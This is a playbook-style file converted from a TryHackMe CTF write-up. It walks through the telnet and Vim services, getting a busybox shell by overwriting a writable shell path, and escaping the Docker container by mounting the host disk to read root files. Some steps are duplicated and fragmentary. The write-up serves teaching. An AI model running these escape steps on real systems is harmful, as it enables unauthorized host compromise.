---
id: challenge-frosteau-busy-with-vim-362909
name: Frosteau Busy with Vim
description: Advent of Cyber '23 — Side Quest 3. Multiple telnet services expose FTP-like file transfer, an interactive Vim session, and eventually a busybox shell — all inside a container that can be escaped to the host. Objectives: Collect four progressive flags Retrieve yetikey3.txt from the host filesystem
category: misc
triggers: [frosteau busy with vim, general, tryhackme, frosteau, busy, vim]
tools: [nmap, python, file, docker]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: elyasuuuuu-write-up-7f225a23a4bd
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Frosteau Busy with Vim

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `elyasuuuuu-write-up-7f225a23a4bd.json` (`TECH-61ED4A697DDE9C37`)
**Source validation:** `imported`

## When to use

- Frosteau Busy with Vim
- general
- TryHackMe

## Steps

### 1. Nmap

Typical ports: The unusual telnet+Vim combination is the core attack surface.

```bash
nmap -sC -sV -p-
```

### 2. Port 8075 — FTP-like service

Connect via telnet: Available commands: Download flag-2-of-4.sh as well — it hints that flag 2 lives in an environment variable.

```bash
telnet  8075
```

### 3. Port 8075 — FTP-like service (command 2)

Connect via telnet: Available commands: Download flag-2-of-4.sh as well — it hints that flag 2 lives in an environment variable.

```bash
ls
get flag-1-of-4.txt
quit
```

### 4. Flag 1 — Direct download

Submit on TryHackMe.

```bash
telnet  8075
get flag-1-of-4.txt
quit
cat flag-1-of-4.txt
```

### 5. Flag 2 — Environment variable via Vim

The script from port 8075 indicates flag 2 is in $FLAG2. In Vim on port 8085: Alternative:

**Expected:** :echo $FLAG2 ... :e /proc/self/environ

### 6. Filesystem exploration in Vim

Key paths: /etc/file/busybox — busybox binary /usr/frosty/sh — writable executable shell path /proc/self/environ — confirms container/busybox environment Port 8065 opens after successful exploit

**Expected:** :Ex

### 7. Method A — Busybox shebang (simplest)

Edit /usr/frosty/sh in Vim: Insert mode (i): Force save: Reconnect on port 8065: Useful alias:

```bash
#!/etc/file/busybox
sh
```

**Expected:** :e /usr/frosty/sh ... :wq!

### 8. Method A — Busybox shebang (simplest) (command 2)

Edit /usr/frosty/sh in Vim: Insert mode (i): Force save: Reconnect on port 8065: Useful alias:

```bash
telnet  8065
```

**Expected:** :e /usr/frosty/sh ... :wq!

### 9. Method A — Busybox shebang (simplest) (command 3)

Edit /usr/frosty/sh in Vim: Insert mode (i): Force save: Reconnect on port 8065: Useful alias:

```bash
alias bb=/etc/file/busybox
bb cat /root/flag-3-of-4.txt
```

**Expected:** :e /usr/frosty/sh ... :wq!

### 10. Flag 4 + yetikey3 — Docker escape to host

From the busybox shell: Mounting the host partition exposes the real /root outside the container.

```bash
bb fdisk -l
# /dev/xvda1 = host root partition

bb mkdir /mnt
bb mount -o rw /dev/xvda1 /mnt
bb ls /mnt/root
bb cat /mnt/root/flag-4-of-4.txt
bb cat /mnt/root/yetikey3.txt
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
